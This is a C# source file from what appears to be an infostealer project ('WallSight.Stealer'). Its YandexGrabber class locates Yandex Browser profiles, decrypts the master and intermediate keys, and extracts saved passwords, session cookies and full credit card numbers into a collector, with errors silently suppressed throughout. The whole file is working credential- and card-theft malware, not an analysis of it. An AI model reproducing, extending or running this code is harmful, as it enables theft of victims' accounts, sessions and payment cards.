using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Microsoft.Data.Sqlite;

namespace WallSight.Stealer.Core.Browsers;

public static class YandexGrabber
{
    public static void Extract()
    {
        string profilePath = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
            "Yandex\\YandexBrowser\\User Data"
        );

        if (!Directory.Exists(profilePath))
            return;

        string localStatePath = Path.Combine(profilePath, "Local State");
        if (!File.Exists(localStatePath))
            return;

        try
        {
            string? encryptedKeyB64 = BrowserGrabberCore.ReadEncryptedKey(localStatePath);
            if (string.IsNullOrEmpty(encryptedKeyB64))
                return;

            byte[] encryptedKey = Convert.FromBase64String(encryptedKeyB64);
            if (encryptedKey.Length < 5 || Encoding.ASCII.GetString(encryptedKey, 0, 5) != "DPAPI")
                return;

            byte[]? masterKey = BrowserGrabberCore.DecryptMasterKeyV10(encryptedKey);
            if (masterKey == null || masterKey.Length == 0)
                return;

            var dbFiles = new List<string>();
            try
            {
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Login Data", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Ya Passman Data", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Cookies", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Web Data", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Account Web Data", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(profilePath, "Ya Credit Cards", SearchOption.AllDirectories)
                );
                dbFiles.AddRange(
                    Directory.GetFiles(
                        profilePath,
                        "Ya Credit Cards For Account",
                        SearchOption.AllDirectories
                    )
                );
            }
            catch
            {
                return;
            }

            foreach (var filePath in dbFiles.Distinct())
            {
                try
                {
                    switch (Path.GetFileName(filePath))
                    {
                        case "Login Data":
                            ProcessLoginData(filePath, masterKey);
                            break;
                        case "Ya Passman Data":
                            ProcessYaPassmanData(filePath, masterKey);
                            break;
                        case "Cookies":
                            ProcessCookies(filePath, masterKey);
                            break;
                        case "Web Data":
                            ProcessWebData(filePath, masterKey);
                            break;
                        case "Account Web Data":
                            ProcessAccountWebData(filePath);
                            break;
                        case "Ya Credit Cards":
                        case "Ya Credit Cards For Account":
                            ProcessYaCreditCards(filePath, masterKey);
                            break;
                    }
                }
                catch { }
            }
        }
        catch { }
    }

    // ---------- Login Data ----------
    private static void ProcessLoginData(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "LoginData");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            using var cmd = conn.CreateCommand();
            cmd.CommandText = "SELECT action_url, username_value, password_value FROM logins";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    string url = reader.GetString(0);
                    string username = reader.GetString(1);
                    byte[] encrypted = (byte[])reader.GetValue(2);
                    string? password = BrowserGrabberCore.DecryptValue(encrypted, masterKey);
                    Collector.YandexLoginData.Add(new YandexLoginData(url, username, password));
                }
                catch { }
            }
        }
        catch { }
        finally
        {
            TryDelete(tempDb);
        }
    }

    // ---------- Ya Passman Data (логины) ----------
    private static void ProcessYaPassmanData(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "YaPassman");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            if (HasMasterPassword(conn))
                return;

            byte[]? dataKey = LoadYandexDataKey(conn, masterKey);
            if (dataKey == null)
                return;

            using var cmd = conn.CreateCommand();
            cmd.CommandText =
                @"SELECT origin_url, username_element, username_value, password_element,
                         signon_realm, password_value, encryption_key_id
                  FROM logins";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    string originUrl = reader.GetString(0);
                    string usernameElem = reader.GetString(1);
                    string usernameVal = reader.GetString(2);
                    string passwordElem = reader.GetString(3);
                    string signonRealm = reader.GetString(4);
                    byte[] encrypted = (byte[])reader.GetValue(5);
                    string? encryptionKeyId = reader.IsDBNull(6) ? null : reader.GetString(6);

                    var aadOptions = new List<byte[]>
                    {
                        ComputeYandexLoginAAD(
                            originUrl,
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        ),
                        ComputeYandexLoginAAD(
                            "",
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        ),
                        BrowserGrabberCore.ComputeSha1Hash(Encoding.UTF8.GetBytes(signonRealm)),
                    };

                    if (!string.IsNullOrEmpty(encryptionKeyId))
                    {
                        byte[] keyIdBytes = Encoding.UTF8.GetBytes(encryptionKeyId);
                        var baseAad = ComputeYandexLoginAAD(
                            originUrl,
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        );
                        var combined = new byte[baseAad.Length + keyIdBytes.Length];
                        Array.Copy(baseAad, 0, combined, 0, baseAad.Length);
                        Array.Copy(keyIdBytes, 0, combined, baseAad.Length, keyIdBytes.Length);
                        aadOptions.Add(combined);
                        aadOptions.Add(BrowserGrabberCore.ComputeSha1Hash(keyIdBytes));
                    }

                    string? password = null;
                    foreach (var aad in aadOptions)
                    {
                        password = DecryptValueWithAAD(encrypted, dataKey, aad);
                        if (password != null)
                            break;
                    }

                    if (password != null)
                        Collector.YandexLoginData.Add(
                            new YandexLoginData(originUrl, usernameVal, password)
                        );
                }
                catch { }
            }
        }
        catch { }
        finally
        {
            TryDelete(tempDb);
        }
    }

    // ---------- Ya Credit Cards ----------
    private static void ProcessYaCreditCards(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "YaCreditCards");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            if (!TableExists(conn, "records"))
                return;

            if (HasMasterPassword(conn))
                return;

            byte[]? dataKey = LoadYandexDataKey(conn, masterKey);
            if (dataKey == null)
                return;

            using var cmd = conn.CreateCommand();
            cmd.CommandText = "SELECT guid, public_data, private_data FROM records";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    string guid = reader.IsDBNull(0) ? "" : reader.GetString(0);
                    string publicData = reader.IsDBNull(1) ? "" : reader.GetString(1);
                    byte[]? privateData = reader.IsDBNull(2) ? null : (byte[])reader.GetValue(2);

                    string nameOnCard = "",
                        expMonth = "",
                        expYear = "";
                    if (!string.IsNullOrEmpty(publicData))
                    {
                        try
                        {
                            using var doc = JsonDocument.Parse(publicData);
                            var root = doc.RootElement;
                            if (root.TryGetProperty("card_holder", out var v1))
                                nameOnCard = v1.GetString() ?? "";
                            if (root.TryGetProperty("expire_date_year", out var v3))
                                expYear = v3.GetString() ?? "";
                            if (root.TryGetProperty("expire_date_month", out var v4))
                                expMonth = v4.GetString() ?? "";
                        }
                        catch { }
                    }

                    string cardNumber = "";
                    if (privateData != null && privateData.Length >= 28)
                    {
                        try
                        {
                            byte[] aad = Encoding.UTF8.GetBytes(guid);

                            byte[] nonce = new byte[12];
                            Array.Copy(privateData, 0, nonce, 0, 12);

                            int ctLen = privateData.Length - 28;
                            byte[] ciphertext = new byte[ctLen];
                            Array.Copy(privateData, 12, ciphertext, 0, ctLen);

                            byte[] tag = new byte[16];
                            Array.Copy(privateData, privateData.Length - 16, tag, 0, 16);

                            byte[] plain = new byte[ctLen];
                            using var aes = new AesGcm(dataKey, 16);
                            aes.Decrypt(nonce, ciphertext, tag, plain, aad);

                            using var doc = JsonDocument.Parse(Encoding.UTF8.GetString(plain));
                            if (doc.RootElement.TryGetProperty("full_card_number", out var v1))
                                cardNumber = v1.GetString() ?? "";
                        }
                        catch { }
                    }

                    if (!string.IsNullOrEmpty(cardNumber))
                        Collector.YandexCards.Add(
                            new YandexCards(nameOnCard, cardNumber, expMonth, expYear)
                        );
                }
                catch { }
            }
        }
        catch { }
        finally
        {
            TryDelete(tempDb);
        }
    }

    // ---------- Cookies ----------
    private static void ProcessCookies(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "Cookies");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            using var cmd = conn.CreateCommand();
            cmd.CommandText =
                "SELECT host_key, name, encrypted_value, path, expires_utc FROM cookies";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    string domain = reader.GetString(0);
                    string cookieName = reader.GetString(1);
                    byte[] encrypted = (byte[])reader.GetValue(2);

                    byte[]? plain = BrowserGrabberCore.DecryptValueBytes(encrypted, masterKey);
                    if (plain == null)
                        continue;

                    plain = StripCookieHash(plain, domain);

                    if (plain == null)
                        continue;

                    string value = Encoding.UTF8.GetString(plain);
                    string path = reader.GetString(3);
                    DateTime expires = DateTime.FromFileTimeUtc(reader.GetInt64(4));

                    Collector.YandexCookies.Add(
                        new YandexCookies(domain, cookieName, value, path, expires)
                    );
                }
                catch { }
            }
        }
        catch { }
        finally
        {
            TryDelete(tempDb);
        }
    }

    // ---------- Web Data ----------
    private static void ProcessWebData(string dbPath, byte[] masterKey)
    {
        string tempDb = BrowserGrabberCore.CopyDatabaseToTemp(dbPath, "WebData");
        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb}");
            conn.Open();

            using var cmd = conn.CreateCommand();
            cmd.CommandText =
                "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards";
            using var reader = cmd.ExecuteReader();

            while (reader.Read())
            {
                try
                {
                    if (reader.IsDBNull(3))
                        continue;

                    string nameOnCard = reader.IsDBNull(0) ? "" : reader.GetString(0);
                    string expMonth = reader.IsDBNull(1)
                        ? ""
                        : reader.GetValue(1)?.ToString() ?? "";
                    string expYear = reader.IsDBNull(2) ? "" : reader.GetValue(2)?.ToString() ?? "";

                    byte[] encrypted = (byte[])reader.GetValue(3);
                    string? cardNumber = BrowserGrabberCore.DecryptValue(encrypted, masterKey);
                    if (string.IsNullOrEmpty(cardNumber))
                        continue;

                    Collector.YandexCards.Add(
                        new YandexCards(nameOnCard, cardNumber, expMonth, expYear)
                    );
                }
                catch { }
            }
        }
        catch { }
        finally
        {
            TryDelete(tempDb);
        }
    }

    // ---------- Account Web Data (пусто на практике, но пусть будет) ----------
    private static void ProcessAccountWebData(string dbPath)
    {
        // Ничего не делаем — карты Яндекса здесь не хранятся.
        // Метод оставлен, если в будущем появится другая логика.
    }

    // ---------- Yandex helpers ----------

    private static bool TableExists(SqliteConnection conn, string name)
    {
        try
        {
            using var cmd = conn.CreateCommand();
            cmd.CommandText = "SELECT 1 FROM sqlite_master WHERE type='table' AND name=@n LIMIT 1";
            cmd.Parameters.AddWithValue("@n", name);
            return cmd.ExecuteScalar() != null;
        }
        catch
        {
            return false;
        }
    }

    private static bool HasMasterPassword(SqliteConnection conn)
    {
        try
        {
            using var cmd = conn.CreateCommand();
            cmd.CommandText = "SELECT sealed_key FROM active_keys";
            var v = cmd.ExecuteScalar() as string;
            return !string.IsNullOrEmpty(v);
        }
        catch
        {
            return false;
        }
    }

    private static byte[]? LoadYandexDataKey(SqliteConnection conn, byte[] masterKey)
    {
        try
        {
            using var cmd = conn.CreateCommand();
            cmd.CommandText = "SELECT value FROM meta WHERE key = 'local_encryptor_data'";
            if (cmd.ExecuteScalar() is byte[] blob)
                return DecryptYandexIntermediateKey(blob, masterKey);
        }
        catch { }
        return null;
    }

    private static byte[]? StripCookieHash(byte[] value, string hostKey)
    {
        if (value.Length < SHA256.HashSizeInBytes)
            return value;

        byte[] hash = SHA256.HashData(Encoding.UTF8.GetBytes(hostKey));
        if (!value.AsSpan(0, SHA256.HashSizeInBytes).SequenceEqual(hash))
            return value;

        return value.AsSpan(SHA256.HashSizeInBytes).ToArray();
    }

    private static string? DecryptValueWithAAD(byte[] encrypted, byte[] key, byte[] aad)
    {
        const int nonceSize = 12;
        const int tagSize = 16;
        const int versionHeaderSize = 3;

        if (encrypted.Length < nonceSize + tagSize)
            return null;

        foreach (int offset in stackalloc[] { 0, versionHeaderSize })
        {
            try
            {
                if (offset == versionHeaderSize)
                {
                    if (
                        encrypted.Length < versionHeaderSize
                        || encrypted[0] != 0x76
                        || encrypted[1] != 0x31
                        || (encrypted[2] != 0x30 && encrypted[2] != 0x31)
                    )
                        continue;
                }

                if (encrypted.Length < offset + nonceSize + tagSize)
                    continue;

                int cipherLen = encrypted.Length - offset - nonceSize - tagSize;
                if (cipherLen <= 0)
                    continue;

                byte[] nonce = new byte[nonceSize];
                Array.Copy(encrypted, offset, nonce, 0, nonceSize);

                byte[] tag = new byte[tagSize];
                Array.Copy(encrypted, encrypted.Length - tagSize, tag, 0, tagSize);

                byte[] ciphertext = new byte[cipherLen];
                Array.Copy(encrypted, offset + nonceSize, ciphertext, 0, cipherLen);

                byte[] plain = new byte[cipherLen];
                using var aes = new AesGcm(key, tagSize);
                aes.Decrypt(nonce, ciphertext, tag, plain, aad);

                return Encoding.UTF8.GetString(plain);
            }
            catch { }
        }
        return null;
    }

    private static byte[] DecryptYandexIntermediateKey(byte[] encrypted, byte[] masterKey)
    {
        byte[] prefix = Encoding.ASCII.GetBytes("v10");
        int idx = BrowserGrabberCore.IndexOf(encrypted, prefix);
        if (idx < 0)
            throw new InvalidDataException("v10 marker not found in local_encryptor_data.");

        int start = idx + prefix.Length;
        const int blobLen = 96;
        if (encrypted.Length < start + blobLen)
            throw new InvalidDataException("Encrypted intermediate key truncated.");

        byte[] encryptedBlock = new byte[blobLen];
        Array.Copy(encrypted, start, encryptedBlock, 0, blobLen);

        byte[]? plaintext = DecryptAesGcmNoAad(encryptedBlock, masterKey);
        if (plaintext == null)
            throw new CryptographicException("AES-GCM decryption failed for intermediate key.");

        byte[] expectedSig = { 0x08, 0x01, 0x12, 0x20 };
        if (
            plaintext.Length < expectedSig.Length
            || !plaintext.AsSpan(0, expectedSig.Length).SequenceEqual(expectedSig)
        )
            throw new InvalidDataException("Invalid protobuf signature on decrypted key.");

        int keyStart = expectedSig.Length;
        if (plaintext.Length < keyStart + 32)
            throw new InvalidDataException("Decrypted intermediate key shorter than 32 bytes.");

        byte[] dataKey = new byte[32];
        Array.Copy(plaintext, keyStart, dataKey, 0, 32);
        return dataKey;
    }

    private static byte[]? DecryptAesGcmNoAad(byte[] encryptedBlock, byte[] key)
    {
        const int nonceSize = 12;
        const int tagSize = 16;
        try
        {
            if (encryptedBlock.Length != nonceSize + 68 + tagSize)
                return null;

            byte[] nonce = new byte[nonceSize];
            Array.Copy(encryptedBlock, 0, nonce, 0, nonceSize);
            byte[] tag = new byte[tagSize];
            Array.Copy(encryptedBlock, encryptedBlock.Length - tagSize, tag, 0, tagSize);
            int cipherLen = encryptedBlock.Length - nonceSize - tagSize;
            byte[] ciphertext = new byte[cipherLen];
            Array.Copy(encryptedBlock, nonceSize, ciphertext, 0, cipherLen);

            byte[] plain = new byte[cipherLen];
            using var aes = new AesGcm(key, tagSize);
            aes.Decrypt(nonce, ciphertext, tag, plain);
            return plain;
        }
        catch
        {
            return null;
        }
    }

    private static byte[] ComputeYandexLoginAAD(
        string originUrl,
        string usernameElement,
        string usernameValue,
        string passwordElement,
        string signonRealm
    )
    {
        using var ms = new MemoryStream();
        using var writer = new BinaryWriter(ms);

        writer.Write(Encoding.UTF8.GetBytes(originUrl));
        writer.Write((byte)0);
        writer.Write(Encoding.UTF8.GetBytes(usernameElement));
        writer.Write((byte)0);
        writer.Write(Encoding.UTF8.GetBytes(usernameValue));
        writer.Write((byte)0);
        writer.Write(Encoding.UTF8.GetBytes(passwordElement));
        writer.Write((byte)0);
        writer.Write(Encoding.UTF8.GetBytes(signonRealm));

        return SHA1.HashData(ms.ToArray());
    }

    private static void TryDelete(string path)
    {
        try
        {
            File.Delete(path);
        }
        catch { }
    }
}
